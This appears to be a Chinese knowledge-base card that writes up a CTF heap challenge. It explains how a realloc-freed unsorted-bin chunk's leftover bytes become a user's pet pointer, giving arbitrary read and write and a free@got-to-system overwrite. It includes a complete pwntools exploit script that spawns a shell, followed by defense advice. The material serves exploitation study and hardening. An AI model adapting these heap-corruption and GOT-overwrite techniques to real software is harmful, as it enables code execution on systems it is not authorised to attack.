---
id: binary-pwn-heap-realloc-unsorted-user-pet-pointer-arb-rw-free-got-system
title: realloc 扩容把 post 内容块 free 进 unsorted bin，新注册用户复用该块时残留 qword 落成 USER.pet 指针：伪造 PET 用 Pet Name 泄任意地址、rename 经 petname 写任意地址把 free@got 改成 system，abandon 时 free('/bin/sh')
type: scenario
domain: binary
path: binary/pwn/heap
technique: realloc-unsorted-user-struct-pet-pointer-arb-rw-free-got-system
tags:
- pwn
- heap
- amd64
- unsorted-bin
- realloc
- struct-reuse
- fake-object
- arbitrary-read-write
- libc-leak
- got-overwrite
- system
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-18'
updated: '2026-12-18'
verification:
  verified_by: V1382
  verified_at: '2026-12-18T22:42:41+08:00'
  notes: 已对照原文核对：USER 0x218 的 pet 偏移 0x208、realloc 扩容 free 旧块进 unsorted bin 后 register 复用残留 qword 成 pet 指针、伪造 PET 经 Pet Name 任意读/rename 写 free@got、magic 校验与 fake_magic、adopt(/bin/sh)+abandon 触发 system，均与原文 exp 一致；PoC 为等价整理，未复跑。
url: /docs/binary/pwn/heap/binary-pwn-heap-realloc-unsorted-user-pet-pointer-arb-rw-free-got-system/
draft: false
kb_aliases:
- realloc 扩容 unsorted bin 复用 用户结构体 pet 指针
- 伪造 PET 结构体 任意读 Pet Name
- rename pet 写任意地址 free@got system
- post 内容残留字节变 USER.pet
- heap user pet pointer realloc unsorted free got system
---

## 一句话结论

64 位「用户-帖子-宠物」堆题的 `USER` 结构体（0x218）里 `pet` 指针在偏移 0x208，而 `edit_post` 把内容块 `realloc` 到更大尺寸时会 `free` 掉旧块（0x230 > fastbin → 进 unsorted bin）。块被释放后残留的内容（`"a"*0x208 + p64(X)`）在「新注册用户」拿到同一块当 `USER` 时，末尾那个 qword 就变成 `user.pet = X`。把 X 设成受控 post 内容块（伪造 `PET{pid, petname, type}`）后，「Pet Name」显示会把 `petname` 当指针打印 → 任意地址读（先泄堆基址、再泄 puts@got 得 libc、再泄 `magic` 过校验）；把 `petname` 改成 `free@got` 后 `rename` 宠物名就把 `system` 写进 `free@got`，最后 `adopt("/bin/sh\0")` + `abandon` 触发 `free("/bin/sh")` = `system("/bin/sh")`。

## 原理

- **对象与堆块**：`USER`（0x218）：`uid`(0)、`name[256]`(4)、`pwd[256]`(0x104)、`flag`(0x204)、`pet` 指针(0x208)、`post` 指针(0x210)。`PET`（0x14）：`pid`(0)、`petname` 指针(8)、`pet_type`(0x10)。注册用户分配 0x218 块；发帖分配 0x110 的结构块 + **任意大小**的内容块；领养宠物分配 0x10001 的名字块 + 0x18 的 PET 块。只有 post 的内容块大小可控。
- **可用的 free 点**：`edit_post` 把内容 size 改大时 `realloc` 会 free 旧内容块；`abandon pet` 会 free PET 块并清 `user.pet`。
- **关键复用**：先发一个 0x230 的 post，内容为 `"a"*0x208 + p64(X)`；`edit_post` 把 size 改成 0x240 → 旧 0x230 块 free 进 unsorted bin；再 `register` 新用户（0x218 请求）→ 分配器从 unsorted bin 切这块，`USER` 结构体就盖在旧内容上。注册时只会写 uid/name/pwd/flag（以及程序自己维护的字段），偏移 0x208 之外的残留字节 —— `p64(X)` —— 就成了该用户的 `pet` 指针。
- **伪造 PET 任意读**：若 `X` 指向一块内容可控的 post 内容块（先发一个 0x100 的 post，内容按 PET 布局摆：`pet.pid`、`pet.petname` 两 qword），登录该用户后菜单显示宠物会打印 `Pet Name:`——读 `pet->petname` 指向的字符串。把 `petname` 放 `puts@got` 就打印 GOT 里的 libc 指针 → 泄 libc；把 `petname` 换成 `magic` 全局地址可泄 `magic`；放 `堆上指针`（如 userdb）可先泄堆基址（`heap_base = leak − 0x230`，由 gdb 定）。
- **伪造 PET 任意写**：`rename` 宠物名会往 `pet->petname` 指向的地址写字符串。把 `petname` 改成 `free@got`、`rename(p64(system))` → `free@got = system`。
- **magic 校验**：程序多处有 `if ((magic ^ *current_user) & 0xFFFF0000) { puts("corrupted object detected"); exit(1); }`。需先借伪造 `petname` 读出 `magic` 的值，并按原 exp 构造 `fake_magic = leak_magic + 0x600000000`（作为伪造 PET 的 `pid`/首 qword，连同 `p64(free@got)` 作为 `petname`），让被校验对象首 dword 相关位与 `magic` 对上，才能继续 edit/rename。
- **触发 system**：`register` 新用户并登录，`adopt("/bin/sh\x00")` 让 PET 名字块保存 `/bin/sh\0`，`abandon pet` 调 `free(pet块/名字块)` → 现在 `free@got` 已是 `system` → `system("/bin/sh")`。
- **注意**：每次复用都需要重新走「发 post(0x230) → edit_post 扩到 0x240 → register 新用户」这套流程；post 的 uid 按全局计数（原 exp 注释：post1 的 uid=2，post2=4，post3=5，post4=7），要在脚本里按顺序推算。

## 触发条件

- 程序有可 realloc 变大的「内容块」（>fastbin 大小，可进 unsorted bin）与固定大小 `USER` 结构体分配，`USER` 的某个指针字段（pet）位于结构体尾部、`register` 不会把整个结构体清零/覆盖该字段。
- 存在把该指针字段当结构体指针解引用的显示/编辑功能：能读（打印 `petname` 字符串）/写（rename 往 `petname` 写）。
- 存在任意地址写目标：`free@got` 可写（Partial RELRO）；程序在退出路径或操作中会 `free` 用户可控的字符串指针（如 abandon pet 的 `/bin/sh`）。
- 有 `magic` 这类 `(magic ^ *ptr) & mask` 校验时需要先能读到 magic 再构造对上（本卡用 Pet Name 任意读实现）。
- glibc 2.23 左右（无 tcache，unsorted bin 复用简单）；amd64，Partial RELRO，No PIE（全局地址固定）。

## 利用步骤

1. `register user1/login`；`post(title, 0x230, "a"*0x208 + p64(userdb-0x10))`；`edit_post(post1_id, 0x240, ...)` 触发 realloc free；退出；`register user2/login user2` → 末尾 qword 成为 user2.pet。
2. 显示宠物 `Pet Type:` 读出 `userdb` 附近的堆指针 → `heap_base = leak − 0x230`。
3. `post2` 0x100 内容 = `p64(puts@got)*2`；`post3` 0x230 内容 = `"a"*0x208 + p64(heap_base+0x940)`（fake_pet 指向 post2 内容块）；`edit_post(post3)` 扩 0x240 → `register user3` → user3.pet = fake_pet；登录 user3 的 `Pet Name:` 打印 puts@got 里的地址 → `libc_base = leak − puts`。
4. `login user2`；`edit_post(post2, 0x100, p64(magic)*4)` → 伪造 PET 的 `petname` 现在是 `magic` 地址；`login user3` 的 `Pet Name:` 泄出 8 字节 `leak_magic`；`fake_magic = leak_magic + 0x600000000`。
5. 再走一遍 `post4(0x230, "a"*0x208+p64(fake_pet)) → edit→0x240 → register user4`（user4.pet=fake_pet）；然后 `login user2; edit_post(post2, 0x100, p64(fake_magic)+p64(free@got))`（伪造 PET 的 pid=fake_magic、petname=free@got）；`login user4`（过 magic 校验）后 `rename(p64(system))` → 把 system 写到 free@got。
6. `register user5; login user5; adopt("/bin/sh\x00"); abandon pet` → `free("/bin/sh")` → `system("/bin/sh")` → shell。

## PoC

```python
from pwn import *
p = process('./chall')                 # 原题远程地址略
libc = ELF('./libc-2.23.so.x86_64')
elf  = ELF('./chall')
userdb = 0x000603158                   # 全局 userdb 指针位置（原题）
magic_addr = 0x603164                  # magic 全局变量地址（原题）

def register(name, pwd): p.sendlineafter(b" >>\n", b"1"); p.sendlineafter(b" >>\n", name); p.sendlineafter(b" >>\n", pwd)
def login(name, pwd):    p.sendlineafter(b" >>\n", b"2"); p.sendlineafter(b" >>\n", name); p.sendlineafter(b" >>\n", pwd)
def logout():            p.sendlineafter(b" >>\n", b"0")
def post(title, size, content):
    p.sendlineafter(b" >>\n", b"1"); p.sendlineafter(b" >>\n", title)
    p.sendlineafter(b" >>\n", str(size).encode()); p.sendlineafter(b" >>\n", content)
def edit_post(pid, title, size, content):
    p.sendlineafter(b" >>\n", b'3'); p.sendlineafter(b"Post id >>\n", str(pid).encode())
    p.sendlineafter(b"New title >>\n", title); p.sendlineafter(b"New content size >>\n", str(size).encode())
    p.sendlineafter(b"Content >>\n", content)
def adopt(name):         p.sendlineafter(b" >>\n", b'5'); p.sendlineafter(b"Name your pet >>\n", name)
def rename(name):        p.sendlineafter(b" >>\n", b'6'); p.sendlineafter(b"Name your pet >>\n", name)
def abandon():           p.sendlineafter(b" >>\n", b'7')

# 1) 首次: 残留 qword 变 user2.pet = userdb-0x10, 泄堆基址
register(b'user1', b'user1'); login(b'user1', b'user1')
post(b'post1', 0x230, b'a'*0x208 + p64(userdb - 0x10))
edit_post(2, b'post1', 0x240, b'post1')     # post 的 uid=2
logout(); register(b'user2', b'user2'); login(b'user2', b'user2')
p.recvuntil(b"Pet Type: "); leak_heap = u64(p.recvline().strip().ljust(8, b'\x00'))
heap_base = leak_heap - 0x230

# 2) fake PET 指向 post2 内容块 -> Pet Name 泄 puts, 得 libc
fake_pet = heap_base + 0x940
post(b'post2', 0x100, p64(elf.got['puts']) * 2)       # uid=4
post(b'post3', 0x230, b'a'*0x208 + p64(fake_pet))       # uid=5
edit_post(5, b'post3', 0x240, b'post3'); logout()
register(b'user3', b'user3'); login(b'user3', b'user3')
p.recvuntil(b"Pet Name: "); leak_libc = u64(p.recvline().strip().ljust(8, b'\x00'))
libc_base = leak_libc - libc.symbols['puts']; system = libc_base + libc.symbols['system']
logout()

# 3) 泄 magic, 构造 fake_magic
login(b'user2', b'user2'); edit_post(4, b'post2', 0x100, p64(magic_addr) * 4); logout()
login(b'user3', b'user3')
p.recvuntil(b"Pet Name: "); leak_magic = u64(p.recvline().strip().ljust(8, b'\x00'))
fake_magic = leak_magic + 0x600000000

# 4) 再伪造一次 user4.pet = fake_pet; 把 fake PET 改成 pid=fake_magic, petname=free@got; rename 写 system
post(b'post4', 0x230, b'a'*0x208 + p64(fake_pet))      # uid=7
edit_post(7, b'post4', 0x240, b'post4'); logout()
register(b'user4', b'user4')
login(b'user2', b'user2'); edit_post(4, b'post2', 0x100, p64(fake_magic) + p64(elf.got['free'])); logout()
login(b'user4', b'user4'); rename(p64(system)); logout()

# 5) adopt('/bin/sh') + abandon -> free('/bin/sh') = system('/bin/sh')
register(b'user5', b'user5'); login(b'user5', b'user5')
adopt(b'/bin/sh\x00'); abandon()
p.interactive()
```

说明：`userdb=0x603158`、`magic=0x603164`、`heap_base+0x940`、`0x230`、`0x600000000` 与 post uid（2/4/5/7）都是原 exp 的实测值，随二进制/堆布局变化；`magic` 校验细节（`(magic ^ *current_user) & 0xFFFF0000`、`fake_magic` 的构造）按原文 exp 给出，未独立复跑。原 exp 的交互提示字符串见各 sendlineafter：` >>\n`、`Post id >>\n`、`New title >>\n`、`New content size >>\n`、`Content >>\n`、`Name your pet >>\n`。

## 变体与关联

- **结构体复用的其它卡**：[[binary-pwn-heap-uaf-struct-reuse-data-pointer]]（UAF 结构体复用改 data 指针任意读写）、[[binary-pwn-heap-unsorted-bin-attack-arbitrary-address-write]]、[[binary-pwn-heap-pointer-field-overwrite-arbitrary-write-got]]。
- **realloc 相关**：[[binary-pwn-heap-realloc-expand-unlink-overlap-arbitrary-alloc]]、[[binary-pwn-heap-realloc-menu-offbyone-tcache-overlap-freehook-setcontext-orw]]、[[binary-pwn-heap-calloc-tcache-overlap-realloc-hook-onegadget]]。
- **变体**：若没有 pet/rename 这种「指针字段读/写」两用结构，可换用 `post title/内容指针` 字段做同样的事；若 `free@got` 不可写（Full RELRO）可转打 `__free_hook=system` 或 `__malloc_hook=one_gadget`。
- **边界**：结构体分配若 memset 清零则残留 qword 不会留下；glibc 有 tcache（≥2.26）时 0x230 先入 tcache/smallbin 行为有差异，需按 glibc 版本调整；`free@got` 是 Partial RELRO 才有。

## 检测与防御

- **代码**：`register` 分配 USER 后要整块清零（或至少 `pet=NULL; post=NULL`），不要让复用块里的残留字节当指针；`realloc` 前先把结构体指针与释放的块解绑；用户对象、PET 等全部做类型化封装，避免「指针字段被外部当对象指针解引用」。
- **构建**：Full RELRO 让 GOT 只读；PIE 提高地址未知度；glibc 高版本（tcache + safe-linking）增加利用难度。
- **审计/检测**：查 `realloc` 增大 `free` 旧块后是否有「重新注册/重新分配」路径；看「以结构体尾部残留 qword 当指针」的迹象；运行期监控 `free@got` 被写、`Pet Name:` 输出 libc 地址等异常。
